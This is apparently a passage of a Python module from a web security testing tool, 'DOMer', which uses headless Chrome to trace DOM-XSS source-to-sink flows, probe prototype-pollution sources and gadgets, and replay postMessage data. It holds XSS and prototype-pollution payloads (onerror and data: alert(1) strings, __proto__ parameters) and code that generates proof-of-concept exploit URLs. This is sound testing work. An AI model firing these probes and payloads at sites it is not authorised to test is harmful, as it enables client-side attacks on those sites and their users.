# ── mitmagick/domer.py ── part of the MitMagick package (assembled by
# mitmagick/__init__.py, which execs these per-concern files into ONE shared
# namespace in order). Names from earlier files (tk, C, Btn, Text95, scroll_menu,
# styled_dropdown, divider, tools_rows, guidance_rows, remember_popup_geometry,
# ProgressPopup, warn_unavailable, attach_tooltip, bind_rightclick_menu,
# webdriver, ChromeOptions, _cj_start_driver, _cj_wait_ready, SELENIUM_AVAILABLE,
# dbg*, …) are already defined when this runs; this file is NOT meant to import
# standalone.
#
# DOMer — a DOM-Invader-style client-side DOM-vulnerability workbench, built on
# MitMagick's own headless-browser engine (the one Clickjacker uses). One window
# whose Options ▾ ▸ Type picks the MODE (it swaps the body widgets); every mode is
# driven by a *headless capture action* (navigate a real browser to a crafted
# state, run instrumentation injected BEFORE the page's own scripts via Chrome
# CDP addScriptToEvaluateOnNewDocument, read the result back). The modes:
#
#   • Source → sink (canary) — inject a unique canary token into each selected
#     SOURCE (query string, hash fragment, cookie, localStorage, sessionStorage,
#     web message / postMessage, form fields) and report every DOM-XSS SINK the
#     token reaches (innerHTML, script.src, document.write, eval, …), with the
#     JavaScript STACK TRACE of each hit. Optional auto-click/auto-fire triggers
#     more handlers after load.
#
#   • Prototype pollution — find a pollution SOURCE (sentinel on Object.prototype
#     through query/hash in __proto__[x] / constructor[prototype][x] / dotted
#     forms, a cookie, or a web message), then find a GADGET (undefined config
#     property a library reads into a sink) and emit an alert(1) PoC.
#
#   • postMessage — MONITOR the messages a page receives, then REPLAY a crafted
#     message (data + target origin) and watch whether it reaches a sink.
#
#   • Augmented DOM — snapshot the live DOM with shadow roots expanded, so a sink
#     buried in a shadow tree or a late-built node is visible; highlight a canary.
#
# The pure logic (URL/cookie/message injection, the gadget/sink catalogs, exploit
# generation, the agent JS) is kept in module-level functions/constants so it is
# unit-testable without a browser; only dom_capture() and the dom_scan_*/
# dom_monitor_* orchestrators drive Selenium. CSP that forbids a sink's payload
# (e.g. no `data:` in script-src) can stop the alert from firing — the scan still
# reports the source/gadget→sink flow, and the log says so.

import json as _dom_json
import re as _dom_re
import threading as _dom_threading
import time as _dom_time
import uuid as _dom_uuid


# ── candidate prototype-pollution vectors: where the payload rides × how the key
# is written. Query/hash take a syntax; cookie/message are serialized forms. ─────
PP_SOURCE_SYNTAXES = [
    ('query string  __proto__[x]',               'query',   'bracket'),
    ('query string  constructor[prototype][x]',  'query',   'constructor'),
    ('query string  __proto__.x (dotted)',       'query',   'dotted'),
    ('hash fragment __proto__[x]',               'hash',    'bracket'),
    ('hash fragment constructor[prototype][x]',  'hash',    'constructor'),
    ('hash fragment __proto__.x (dotted)',       'hash',    'dotted'),
    ('cookie        __proto__[x]',               'cookie',  'bracket'),
    ('web message   {"__proto__":{x}} (JSON)',   'message', 'json'),
]

# ── candidate canary SOURCES (DOMer's source→sink tracer). Each injects a unique
# token into one input channel; a sink that receives the token is a flow. ────────
DOM_CANARY_SOURCES = [
    ('query',          'Query string'),
    ('hash',           'Hash fragment'),
    ('cookie',         'Cookie'),
    ('localStorage',   'localStorage'),
    ('sessionStorage', 'sessionStorage'),
    ('message',        'Web message'),
    ('form',           'Form fields'),
]

# ── known client-side prototype-pollution gadgets (undefined config properties
# that libraries read and feed into a sink). A pragmatic subset of the canon. ────
PP_GADGETS = [
    'transport_url', 'hitCallback', 'src', 'url', 'html', 'innerHTML',
    'template', 'sequence', 'value', 'data', 'text', 'content', 'href',
    'srcdoc', 'action',
]

# ── sink → (human description, alert(1) payload the gadget is polluted TO for a
# working PoC). The default covers any script-src style sink. ────────────────────
PP_SINK_PAYLOADS = {
    'script.src':         ('script src', 'data:,alert(1);'),
    'script.text':        ('script text', 'alert(1)'),
    'script[src]':        ('script src attribute', 'data:,alert(1);'),
    'iframe.src':         ('iframe src', 'data:text/html,<script>alert(1)</script>'),
    'iframe.srcdoc':      ('iframe srcdoc', '<script>alert(1)</script>'),
    'iframe[src]':        ('iframe src attribute',
                           'data:text/html,<script>alert(1)</script>'),
    'innerHTML':          ('innerHTML', '<img src=x onerror=alert(1)>'),
    'outerHTML':          ('outerHTML', '<img src=x onerror=alert(1)>'),
    'insertAdjacentHTML': ('insertAdjacentHTML', '<img src=x onerror=alert(1)>'),
    'document.write':     ('document.write', '<img src=x onerror=alert(1)>'),
    'document.writeln':   ('document.writeln', '<img src=x onerror=alert(1)>'),
    'eval':               ('eval', 'alert(1)'),
    'Function':           ('Function()', 'alert(1)'),
    'setTimeout':         ('setTimeout(string)', 'alert(1)'),
    'setInterval':        ('setInterval(string)', 'alert(1)'),
}
PP_DEFAULT_PAYLOAD = 'data:,alert(1);'


def pp_payload_for_sink(sink):
    """The alert(1) payload value a gadget is polluted to for `sink`'s PoC."""
    entry = PP_SINK_PAYLOADS.get(sink)
    if entry:
        return entry[1]
    # An attribute-style sink we didn't special-case (e.g. 'a[href]'): a
    # javascript: URL fits most href/src sinks that aren't scripts.
    if sink.endswith('[href]') or sink.endswith('.href'):
        return 'javascript:alert(1)'
    return PP_DEFAULT_PAYLOAD


def pp_sink_description(sink):
    """A short human label for `sink` (for the findings list)."""
    entry = PP_SINK_PAYLOADS.get(sink)
    return entry[0] if entry else sink


# ── URL / pollution-parameter construction ──────────────────────────────────────
def pp_pollution_param(prop, value, syntax='bracket', encode=True):
    """One `key=value` pollution parameter in `syntax`:
      bracket      → __proto__[<prop>]=<value>
      constructor  → constructor[prototype][<prop>]=<value>
      dotted       → __proto__.<prop>=<value>
    `value` is percent-encoded when `encode` (off for exploit URLs, so a
    `data:,alert(1);` payload stays readable and matches what a browser accepts)."""
    val = _dom_quote(value, safe='') if encode else value
    if syntax == 'constructor':
        key = 'constructor[prototype][%s]' % prop
    elif syntax == 'dotted':
        key = '__proto__.%s' % prop
    else:
        key = '__proto__[%s]' % prop
    return '%s=%s' % (key, val)


def _dom_quote(s, safe=''):
    """urllib.parse.quote without a module-level import name clash."""
    from urllib.parse import quote
    return quote(s, safe=safe)


def pp_build_pollution_url(base, prop, value, where='query', syntax='bracket',
                           encode=True):
    """`base` with a prototype-pollution parameter appended to its query string
    (`where='query'`) or hash fragment (`where='hash'`). Preserves an existing
    query/fragment and the rest of the URL."""
    base = base or ''
    hpos = base.find('#')
    head = base[:hpos] if hpos != -1 else base
    frag = base[hpos + 1:] if hpos != -1 else ''
    param = pp_pollution_param(prop, value, syntax, encode=encode)
    if where == 'hash':
        frag = (frag + '&' + param) if frag else param
    else:
        head = head + ('&' if '?' in head else '?') + param
    if frag or where == 'hash':
        return head + '#' + frag
    return head


def pp_exploit_url(base, gadget, sink, where='query', syntax='bracket'):
    """A proof-of-concept URL that pollutes `gadget` with `sink`'s alert(1)
    payload — e.g. <base>?__proto__[transport_url]=data:,alert(1); for a
    transport_url→script.src gadget. Payload left un-encoded (readable, and what
    a browser accepts for these sinks)."""
    return pp_build_pollution_url(base, gadget, pp_payload_for_sink(sink),
                                  where=where, syntax=syntax, encode=False)


def pp_message_payload(prop, value, json_form=True):
    """The postMessage data that pollutes Object.prototype[`prop`] when a page
    deep-merges received message data. A JSON string `{"__proto__":{prop:value}}`
    (the form most merge helpers parse)."""
    data = {'__proto__': {prop: value}}
    return _dom_json.dumps(data) if json_form else data


def pp_exploit_poc(base, gadget, sink, where='query', syntax='bracket'):
    """A copy-ready PoC for a (gadget→sink) finding on vector `where`/`syntax`.
    Returns (kind, text): kind 'url' for a navigable query/hash URL, else 'snippet'
    for a cookie / postMessage JavaScript one-liner that Open cannot navigate."""
    payload = pp_payload_for_sink(sink)
    if where in ('query', 'hash'):
        return 'url', pp_exploit_url(base, gadget, sink, where, syntax)
    if where == 'cookie':
        return 'snippet', 'document.cookie = %s;' % _dom_json.dumps(
            'mmpp=' + pp_pollution_param(gadget, payload, syntax, encode=False))
    if where == 'message':
        return 'snippet', 'targetWindow.postMessage(%s, "*");' % (
            pp_message_payload(gadget, payload))
    return 'snippet', pp_pollution_param(gadget, payload, syntax, encode=False)


# ── the instrumentation agent (JavaScript) ─────────────────────────────────────
def dom_instrument_agent(markers=None, seeds=None):
    """Instrumentation injected BEFORE the page's own scripts. It:
      • seeds localStorage / sessionStorage from `seeds` (so a storage SOURCE is
        in place before the page reads it);
      • records alert()/confirm()/prompt() (suppressing the native dialog so
        headless Chrome doesn't block), console output and page errors;
      • monitors incoming web messages (addEventListener('message'));
      • hooks every DOM-XSS SINK (innerHTML/outerHTML/insertAdjacentHTML,
        script.src/script.text, iframe.src/srcdoc, setAttribute(src|href|srcdoc|
        action|formaction), document.write/writeln, eval, Function, setTimeout/
        setInterval(string)) and, when a sunk value contains one of `markers`,
        records {sink, marker, value, stack} into window.__mm.flows.
    When `markers` is empty NO flows are recorded (used by the pollution SOURCE
    scan, which reads Object.prototype back directly). Everything is wrapped so a
    failure never breaks the page under test."""
    markers_js = _dom_json.dumps(list(markers or []))
    seeds_js = _dom_json.dumps(seeds or {'local': {}, 'session': {}})
    return (r"""
(function () {
  try {
    if (window.__mm) { return; }
    var MARKERS = %s, SEED = %s;
    var mm = window.__mm = {alerts: [], console: [], errors: [], flows: [],
                            messages: []};
    try { var L = SEED.local || {}; for (var k in L) localStorage.setItem(k, L[k]); } catch (e) {}
    try { var S = SEED.session || {}; for (var k in S) sessionStorage.setItem(k, S[k]); } catch (e) {}
    function clip(v) { try { v = String(v); return v.length > 400 ? v.slice(0, 400) + '…' : v; } catch (e) { return ''; } }
    function stack() { try { return String((new Error()).stack || ''); } catch (e) { return ''; } }
    function markerIn(v) {
      try { v = String(v); for (var i = 0; i < MARKERS.length; i++)
        if (MARKERS[i] && v.indexOf(MARKERS[i]) !== -1) return MARKERS[i];
      } catch (e) {} return null;
    }
    function hit(sink, v) {
      try {
        if (v == null) return;
        var m = markerIn(v);
        if (m === null) return;                 // only record marker/canary hits
        mm.flows.push({sink: sink, marker: m, value: clip(v), stack: stack()});
      } catch (e) {}
    }
    function rec(k, v) { try { mm[k].push(String(v)); } catch (e) {} }
    ['alert', 'confirm', 'prompt'].forEach(function (fn) {
      try {
        window[fn] = function (a) {
          rec('alerts', fn + '(' + (a === undefined ? '' : a) + ')');
          return fn === 'confirm' ? true : (fn === 'prompt' ? '' : undefined);
        };
      } catch (e) {}
    });
    ['log', 'warn', 'error', 'info'].forEach(function (fn) {
      try {
        var orig = console[fn] ? console[fn].bind(console) : function () {};
        console[fn] = function () {
          try { rec('console', Array.prototype.join.call(arguments, ' ')); } catch (e) {}
          return orig.apply(console, arguments);
        };
      } catch (e) {}
    });
    window.addEventListener('error', function (e) {
      rec('errors', (e && (e.message || e.type)) || 'error');
    });
    try {
      window.addEventListener('message', function (e) {
        try {
          var d = e.data;
          mm.messages.push({origin: String(e.origin || ''),
                            data: clip(typeof d === 'object' ? JSON.stringify(d) : d)});
        } catch (x) {}
      }, true);
    } catch (e) {}
    function hookProp(proto, name, label) {
      try {
        var d = Object.getOwnPropertyDescriptor(proto, name);
        if (!d || !d.set) return;
        Object.defineProperty(proto, name, {
          configurable: true, enumerable: d.enumerable,
          get: function () { return d.get ? d.get.call(this) : undefined; },
          set: function (v) { hit(label, v); return d.set.call(this, v); }
        });
      } catch (e) {}
    }
    if (window.HTMLScriptElement) { hookProp(HTMLScriptElement.prototype, 'src', 'script.src');
      hookProp(HTMLScriptElement.prototype, 'text', 'script.text'); }
    if (window.HTMLIFrameElement) { hookProp(HTMLIFrameElement.prototype, 'src', 'iframe.src');
      hookProp(HTMLIFrameElement.prototype, 'srcdoc', 'iframe.srcdoc'); }
    hookProp(Element.prototype, 'innerHTML', 'innerHTML');
    hookProp(Element.prototype, 'outerHTML', 'outerHTML');
    try {
      var oia = Element.prototype.insertAdjacentHTML;
      Element.prototype.insertAdjacentHTML = function (p, v) { hit('insertAdjacentHTML', v); return oia.call(this, p, v); };
    } catch (e) {}
    try {
      var osa = Element.prototype.setAttribute;
      Element.prototype.setAttribute = function (n, v) {
        if (/^(src|href|srcdoc|action|formaction)$/i.test(n))
          hit((this.tagName || '').toLowerCase() + '[' + String(n).toLowerCase() + ']', v);
        return osa.call(this, n, v);
      };
    } catch (e) {}
    try { var dw = document.write; document.write = function (v) { hit('document.write', v); return dw.call(document, v); }; } catch (e) {}
    try { var dwl = document.writeln; document.writeln = function (v) { hit('document.writeln', v); return dwl.call(document, v); }; } catch (e) {}
    try { var oe = window.eval; window.eval = function (v) { hit('eval', v); return oe(v); }; } catch (e) {}
    try {
      var OF = window.Function;
      window.Function = function () { try { hit('Function', Array.prototype.join.call(arguments, ',')); } catch (e) {} return OF.apply(this, arguments); };
      window.Function.prototype = OF.prototype;
    } catch (e) {}
    ['setTimeout', 'setInterval'].forEach(function (fn) {
      try {
        var of = window[fn];
        window[fn] = function (f) { if (typeof f === 'string') hit(fn, f); return of.apply(window, arguments); };
      } catch (e) {}
    });
  } catch (e) {}
})();
""" % (markers_js, seeds_js))


# Back-compat alias name kept short; the base agent with no markers (alert /
# console / message capture only) is what the Repeater JS-render uses.
PP_BASE_AGENT = dom_instrument_agent()


# After-load DOM scan: catch a marker that reached an attribute/sink without
# going through a hooked setter (e.g. a node built with the marker already on
# it, or inside a shadow root). arguments[0] is a list of markers. Returns a list
# of {sink, marker, value}. Walks shadow roots too.
DOM_DOM_SCAN_JS = r"""
var MARKERS = arguments[0] || [], hits = [];
function mk(v) { if (v == null) return null; v = String(v);
  for (var i = 0; i < MARKERS.length; i++) if (MARKERS[i] && v.indexOf(MARKERS[i]) !== -1) return MARKERS[i];
  return null; }
function push(sink, m, v) { hits.push({sink: sink, marker: m, value: String(v).slice(0, 400)}); }
function scan(root) {
  try {
    Array.prototype.forEach.call(root.querySelectorAll('*'), function (el) {
      var tag = (el.tagName || '').toLowerCase();
      if (tag === 'script') {
        var m = mk(el.src); if (m) push('script.src', m, el.src);
        m = mk(el.textContent); if (m) push('script.text', m, el.textContent);
      }
      ['src', 'href', 'srcdoc', 'action', 'formaction'].forEach(function (a) {
        if (el.hasAttribute && el.hasAttribute(a)) {
          var v = el.getAttribute(a), m = mk(v);
          if (m) push(tag + '[' + a + ']', m, v);
        }
      });
      if (el.shadowRoot) scan(el.shadowRoot);
    });
  } catch (e) {}
}
scan(document);
return hits;
"""


# Serialize the live DOM with shadow roots expanded (an "augmented DOM"), so a
# node a sink built inside a shadow tree is visible. arguments[0] = canary (or '').
DOM_AUGMENT_JS = r"""
var CANARY = arguments[0] || '', out = [];
function esc(s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;'); }
function attrs(el) {
  var s = '';
  try { Array.prototype.forEach.call(el.attributes || [], function (a) {
    s += ' ' + a.name + '="' + esc(a.value) + '"'; }); } catch (e) {}
  return s;
}
function walk(node, depth) {
  var pad = new Array(depth + 1).join('  ');
  if (node.nodeType === 1) {
    var tag = node.tagName.toLowerCase();
    var line = pad + '<' + tag + attrs(node) + '>';
    if (CANARY && node.outerHTML && node.outerHTML.indexOf(CANARY) !== -1) line += '    ‹canary›';
    out.push(line);
    if (node.shadowRoot) { out.push(pad + '  #shadow-root'); walk(node.shadowRoot, depth + 2); }
    Array.prototype.forEach.call(node.childNodes, function (c) { walk(c, depth + 1); });
  } else if (node.nodeType === 11) {
    Array.prototype.forEach.call(node.childNodes, function (c) { walk(c, depth); });
  } else if (node.nodeType === 3) {
    var t = (node.textContent || '').trim();
    if (t) out.push(pad + esc(t.length > 120 ? t.slice(0, 120) + '…' : t));
  }
}
try { walk(document.documentElement, 0); } catch (e) { out.push('(' + e + ')'); }
return out.join('\n');
"""


def dom_postload_js(messages=None, fill_forms=False, click=False, form_value=''):
    """JavaScript run AFTER load to exercise post-load SOURCES / auto-fire:
      • post each string in `messages` to the page (window.postMessage, '*') both
        raw and, when it parses, as the decoded object;
      • when `fill_forms`, put `form_value` in every text input / textarea and
        fire input+change (so a source that reads a field value is exercised);
      • when `click`, click every button / [onclick] / [role=button] to trigger
        more handlers (anchors are skipped so the page can't navigate away).
    Returns the number of (messages, fields, clicks) exercised for the log."""
    return (r"""
var MSGS = %s, FILL = %s, CLICK = %s, FV = %s, n = [0, 0, 0];
try {
  MSGS.forEach(function (m) {
    try { window.postMessage(m, '*'); n[0]++; } catch (e) {}
    try { window.postMessage(JSON.parse(m), '*'); } catch (e) {}
  });
} catch (e) {}
if (FILL) { try {
  Array.prototype.forEach.call(document.querySelectorAll(
      'input[type=text],input[type=search],input[type=url],input:not([type]),textarea'),
    function (el) {
      try { el.value = FV;
        el.dispatchEvent(new Event('input', {bubbles: true}));
        el.dispatchEvent(new Event('change', {bubbles: true})); n[1]++; } catch (e) {}
    });
} catch (e) {} }
if (CLICK) { try {
  Array.prototype.forEach.call(document.querySelectorAll(
      'button,[onclick],[role=button],input[type=button],input[type=submit]'),
    function (el) { try { el.click(); n[2]++; } catch (e) {} });
} catch (e) {} }
return n;
""" % (_dom_json.dumps(list(messages or [])),
       'true' if fill_forms else 'false',
       'true' if click else 'false',
       _dom_json.dumps(form_value or '')))


# ── the headless capture engine (the shared "headless capture action") ─────────
def _dom_set_cookies(driver, is_chrome, url, cookies, log=None):
    """Put `cookies` ({name: value}) in place for `url` before it loads. Chrome
    uses CDP Network.setCookie (no pre-navigation needed); other browsers navigate
    to the origin first, add the cookies, then the caller loads `url`."""
    if not cookies:
        return
    if is_chrome:
        for name, value in cookies.items():
            try:
                driver.execute_cdp_cmd('Network.setCookie',
                                       {'name': name, 'value': value, 'url': url})
            except Exception:
                dbg_warn('domer: CDP setCookie failed', cat='domer')
        return
    from urllib.parse import urlsplit
    p = urlsplit(url)
    origin = '%s://%s/' % (p.scheme or 'https', p.netloc)
    try:
        driver.get(origin)
        for name, value in cookies.items():
            try:
                driver.add_cookie({'name': name, 'value': value})
            except Exception:
                dbg_warn('domer: add_cookie failed', cat='domer')
    except Exception:
        if log:
            log('could not pre-seed cookies', tag='warn')


def dom_capture(url, *, markers=None, seeds=None, cookies=None, readback_js=None,
                postload_js=None, settle_ms=700, timeout=20, want_dom_tree=False,
                canary='', log=None):
    """Navigate a headless browser to `url`, run instrumentation, and read the
    result back. Returns a dict:
        ok, error, url, final_url, title,
        alerts[], console[], errors[], messages[],   (from window.__mm)
        flows[],                                      ({sink, marker, value, stack})
        readback,                                     (result of readback_js, if given)
        postload,                                     (result of postload_js, if given)
        dom,                                          (final serialized outerHTML)
        dom_tree                                      (augmented DOM, if want_dom_tree)
    The instrumentation agent (markers/seeds) always runs; `cookies` are placed
    before load. Chrome is preferred (its CDP injects the agent before the page's
    own scripts); Firefox falls back to injecting after load (pre-DOMContentLoaded
    sinks/alerts may be missed). Runs on a worker thread. Raises RuntimeError when
    no headless browser is available."""
    if not globals().get('SELENIUM_AVAILABLE'):
        raise RuntimeError('Selenium is not installed — cannot render the page.')
    res = {'ok': False, 'error': None, 'url': url, 'final_url': url, 'title': '',
           'alerts': [], 'console': [], 'errors': [], 'messages': [],
           'flows': [], 'readback': None, 'postload': None, 'dom': '',
           'dom_tree': ''}
    agent = dom_instrument_agent(markers, seeds)
    driver, is_chrome = _cj_start_driver(log)
    try:
        try:
            driver.set_page_load_timeout(timeout)
        except Exception:
            pass
        injected = False
        if is_chrome:
            try:
                driver.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument',
                                       {'source': agent})
                injected = True
            except Exception:
                dbg_warn('domer: CDP inject failed; late inject', cat='domer')
        _dom_set_cookies(driver, is_chrome, url, cookies, log=log)
        try:
            driver.get(url)
        except Exception as e:
            if log:
                log('page load reported: %s (reading anyway)' % e, tag='warn')
        if not injected:
            try:
                driver.execute_script(agent)
            except Exception:
                dbg_exc('domer: late agent inject failed', cat='domer')
        _cj_wait_ready(driver)
        if postload_js:
            try:
                res['postload'] = driver.execute_script(postload_js)
            except Exception:
                dbg_exc('domer: postload_js failed', cat='domer')
        if settle_ms:
            _dom_time.sleep(settle_ms / 1000.0)
        for key, js in (('final_url', 'return document.location.href'),
                        ('title', 'return document.title')):
            try:
                res[key] = driver.execute_script(js) or res[key]
            except Exception:
                pass
        try:
            mm = driver.execute_script('return window.__mm || null') or {}
            for k in ('alerts', 'console', 'errors', 'messages', 'flows'):
                res[k] = list(mm.get(k) or [])
        except Exception:
            dbg_exc('domer: __mm readback failed', cat='domer')
        if markers:
            try:
                have = {(f.get('sink'), f.get('marker')) for f in res['flows']}
                for h in (driver.execute_script(DOM_DOM_SCAN_JS, list(markers)) or []):
                    key = (h.get('sink'), h.get('marker'))
                    if key not in have:
                        have.add(key)
                        res['flows'].append({'sink': h.get('sink'),
                                             'marker': h.get('marker'),
                                             'value': h.get('value', ''),
                                             'stack': '(found by post-load DOM scan)'})
            except Exception:
                dbg_exc('domer: DOM scan failed', cat='domer')
        if readback_js:
            try:
                res['readback'] = driver.execute_script(readback_js)
            except Exception:
                dbg_exc('domer: readback_js failed', cat='domer')
        if want_dom_tree:
            try:
                res['dom_tree'] = driver.execute_script(DOM_AUGMENT_JS, canary) or ''
            except Exception:
                dbg_exc('domer: augmented DOM failed', cat='domer')
        try:
            res['dom'] = driver.execute_script(
                'return document.documentElement.outerHTML') or ''
        except Exception:
            pass
        res['ok'] = True
    finally:
        try:
            driver.quit()
        except Exception:
            dbg_exc('domer: driver quit failed', cat='domer')
    return res


# ── scan orchestration ─────────────────────────────────────────────────────────
def _dom_token():
    """A short unique token so one scan's sentinels can't collide with another's
    (or with a real page property)."""
    return _dom_uuid.uuid4().hex[:8]


def _dom_sink_set(flows, marker=None):
    """Ordered unique sink names in `flows`, optionally only those for `marker`."""
    out = []
    for f in flows or []:
        if marker is not None and f.get('marker') != marker:
            continue
        s = f.get('sink')
        if s and s not in out:
            out.append(s)
    return out


def _pp_inject_kwargs(base, where, syntax, prop, value):
    """Capture kwargs (url / cookies / seeds / postload) that put a prototype-
    pollution payload (prop=value in `syntax`) into the `where` channel."""
    if where in ('query', 'hash'):
        return {'url': pp_build_pollution_url(base, prop, value, where, syntax)}
    if where == 'cookie':
        return {'url': base,
                'cookies': {'mmpp': pp_pollution_param(prop, value, syntax,
                                                       encode=False)}}
    if where == 'message':
        return {'url': base,
                'postload_js': dom_postload_js(
                    messages=[pp_message_payload(prop, value)])}
    return {'url': base}


def pp_scan_sources(base, log=None, token=None, vectors=None):
    """Load `base` once per candidate vector with a sentinel property injected,
    and return the confirmed pollution vectors (those that landed the sentinel on
    Object.prototype). Each: {label, where, syntax, url}."""
    token = token or _dom_token()
    prop = 'mmpp' + token
    val = 'mmval' + token
    readback = ('return (Object.prototype[%s] === undefined) ? null : '
                'String(Object.prototype[%s]);'
                % (_dom_json.dumps(prop), _dom_json.dumps(prop)))
    found = []
    for label, where, syntax in (vectors or PP_SOURCE_SYNTAXES):
        kw = _pp_inject_kwargs(base, where, syntax, prop, val)
        if log:
            log('probing %s …' % label)
        try:
            res = dom_capture(readback_js=readback, settle_ms=400, log=None, **kw)
        except Exception as e:
            if log:
                log('  probe failed: %s' % e, tag='warn')
            continue
        if res.get('readback') == val:
            found.append({'label': label, 'where': where, 'syntax': syntax,
                          'url': kw.get('url', base)})
            if log:
                log('  POLLUTED Object.prototype via %s' % label, tag='ok')
    return found


def pp_scan_gadgets(base, where='query', syntax='bracket', gadgets=None,
                    log=None, token=None):
    """For a confirmed source (`where`+`syntax`), pollute each gadget to a unique
    marker and report those whose marker reached a DOM-XSS sink. Each finding:
    {gadget, sink, description, where, syntax, exploit, exploit_kind}."""
    token = token or _dom_token()
    findings = []
    for g in (gadgets or PP_GADGETS):
        marker = 'mmgdt%s%s' % (token, _dom_re.sub(r'[^A-Za-z0-9]', '', g))
        kw = _pp_inject_kwargs(base, where, syntax, g, marker)
        if log:
            log('testing gadget %s …' % g)
        try:
            res = dom_capture(markers=[marker], settle_ms=600, log=None, **kw)
        except Exception as e:
            if log:
                log('  gadget test failed: %s' % e, tag='warn')
            continue
        for sink in _dom_sink_set(res.get('flows'), marker):
            kind, poc = pp_exploit_poc(base, g, sink, where, syntax)
            findings.append({
                'gadget': g, 'sink': sink, 'description': pp_sink_description(sink),
                'where': where, 'syntax': syntax,
                'exploit': poc, 'exploit_kind': kind,
            })
            if log:
                log('  GADGET %s reaches %s' % (g, sink), tag='ok')
    return findings


def _dom_canary_tokens(token, sources):
    """{source_key: canary_token} — one distinct token per selected source so a
    sink hit's value says which source reached it."""
    return {s: 'mmcan%s%s' % (token, s[:4]) for s in sources}


def dom_scan_canary(base, sources, token=None, auto_click=False, log=None):
    """Inject a distinct canary into every selected SOURCE in one load, then
    return the source→sink flows. Each: {source, source_label, sink, value,
    stack}. `sources` is a subset of DOM_CANARY_SOURCES keys."""
    token = token or _dom_token()
    tokens = _dom_canary_tokens(token, sources)
    labels = dict(DOM_CANARY_SOURCES)
    cookies, seeds, messages = {}, {'local': {}, 'session': {}}, []
    fill_forms = False
    # Build the injected state (kept explicit per source for clarity).
    url = base
    for s in sources:
        tk_ = tokens[s]
        if s == 'query':
            url = url + ('&' if '?' in url.split('#', 1)[0] else '?') + 'mmc=' + tk_
        elif s == 'hash':
            url = url + ('&' if '#' in url else '#') + 'mmc=' + tk_
        elif s == 'cookie':
            cookies['mmc'] = tk_
        elif s == 'localStorage':
            seeds['local']['mmc'] = tk_
        elif s == 'sessionStorage':
            seeds['session']['mmc'] = tk_
        elif s == 'message':
            messages.append(tk_)
        elif s == 'form':
            fill_forms = True
    postload = dom_postload_js(messages=messages, fill_forms=fill_forms,
                               click=auto_click,
                               form_value=tokens.get('form', ''))
    if log:
        log('injecting canary into: %s' % ', '.join(labels.get(s, s)
                                                     for s in sources))
    res = dom_capture(url=url, markers=list(tokens.values()), seeds=seeds,
                      cookies=cookies, postload_js=postload, settle_ms=800,
                      log=None)
    tok2src = {v: k for k, v in tokens.items()}
    flows = []
    for f in res.get('flows') or []:
        src = tok2src.get(f.get('marker'))
        if not src:
            continue
        flows.append({'source': src, 'source_label': labels.get(src, src),
                      'sink': f.get('sink'), 'value': f.get('value', ''),
                      'stack': f.get('stack', '')})
        if log:
            log('  %s → %s' % (labels.get(src, src), f.get('sink')), tag='ok')
    return flows


def dom_monitor_messages(base, auto_click=False, log=None):
    """Load `base` and return the web messages it received (each {origin, data}),
    plus any alerts/errors, so a postMessage handler's behaviour is visible."""
    postload = dom_postload_js(click=auto_click)
    res = dom_capture(url=base, postload_js=postload, settle_ms=900, log=None)
    if log:
        log('captured %d message(s)' % len(res.get('messages') or []),
            tag='ok' if res.get('messages') else None)
    return res


def dom_send_message(base, data, token=None, log=None):
    """Load `base`, post `data` (string) to it, and report whether a marked copy
    reached a sink. Returns {flows, alerts, marker}. The marker is woven into the
    data so a sink that echoes it is attributable."""
    token = token or _dom_token()
    marker = 'mmmsg' + token
    tagged = data.replace('§MARK§', marker) if '§MARK§' in data else data
    markers = [marker] if marker in tagged else []
    res = dom_capture(url=base, markers=markers,
                      postload_js=dom_postload_js(messages=[tagged]),
                      settle_ms=800, log=None)
    if log:
        for s in _dom_sink_set(res.get('flows')):
            log('  message reached %s' % s, tag='ok')
    return {'flows': res.get('flows') or [], 'alerts': res.get('alerts') or [],
            'marker': marker}


def dom_snapshot(base, canary='', log=None):
    """Load `base` and return its augmented DOM (shadow roots expanded) as text."""
    res = dom_capture(url=base, want_dom_tree=True, canary=canary, settle_ms=800,
                      log=None)
    if log:
        log('DOM snapshot captured (%d chars)' % len(res.get('dom_tree') or ''),
            tag='ok')
    return res.get('dom_tree') or ''


# ── the dialog ─────────────────────────────────────────────────────────────────
# DOMer modes: (key, menu label). Options ▾ ▸ Type picks one; _show_mode
# builds that mode's widgets into the swappable body frame.
DOM_MODES = [
    ('canary',      'Source → sink'),
    ('protopp',     'Prototype pollution'),
    ('postmessage', 'postMessage'),
    ('dom',         'Augmented DOM'),
]
_DOM_MODE_LABELS = dict(DOM_MODES)


class DOMerDialog(tk.Toplevel):
    """DOM-Invader-style DOM-vulnerability workbench. Options ▾ ▸ Type swaps the
    body between the source→sink canary tracer, the prototype-pollution
    scanner/exploit builder, the postMessage monitor + replay, and the
    augmented-DOM view; Options ▾ ▸ Manage holds each type's settings (sources,
    auto-click, target URL, highlighted canary). The target URL is
    shared by every mode; the title bar names the type and the target. Each
    action is a headless capture, narrated in the Log pane; every type keeps its
    own log, shown while that type is selected."""

    _CELL_MAX = 1000                 # chars shown in one table cell

    def __init__(self, parent, node=None, on_save=None, mode='canary'):
        super().__init__(parent, bg=C['bg'])
        self.node = node
        self._on_save = on_save          # unused (produces no node); kept uniform
        self.title('DOMer')
        self.configure(bg=C['bg'])
        self.geometry('940x660')
        self.minsize(680, 500)
        remember_popup_geometry(self, 'DOMerDialog')

        self._busy = False
        # per-mode state
        self._sources = []               # PP confirmed vectors
        self._findings = []              # PP gadget→sink findings
        self._flows = []                 # canary flows
        self._messages = []              # postMessage monitor results
        self._dom_tree = ''              # last augmented-DOM snapshot
        self._tables = []                # the current mode's result tables
        self._logs = {k: [] for k, _l in DOM_MODES}     # log lines per type
        self._run_mode = None            # the type whose action is running

        url = ''
        if node is not None:
            url = getattr(node, 'req_url', '') or getattr(node, 'url', '') or ''
        self.target_var = tk.StringVar(value=url)
        self.exploit_var = tk.StringVar(value='')
        self._mode = mode if mode in _DOM_MODE_LABELS else 'canary'
        # canary source toggles + auto-click (shared across rebuilds)
        self._src_vars = {k: tk.BooleanVar(value=k in ('query', 'hash'))
                          for k, _l in DOM_CANARY_SOURCES}
        self._auto_var = tk.BooleanVar(value=False)
        self._pm_data_var = tk.StringVar(value='{"type":"ping","payload":"§MARK§"}')
        self._canary_var = tk.StringVar(value='')

        self._build()
        self.bind('<Escape>', lambda _e=None: self._on_escape())

    # ── UI scaffold (shared) ──
    def _build(self):
        # One line: the first pane's label(s), see _head, and Options ▾ at the
        # far right (in the same grid cell as a second label, over its right end).
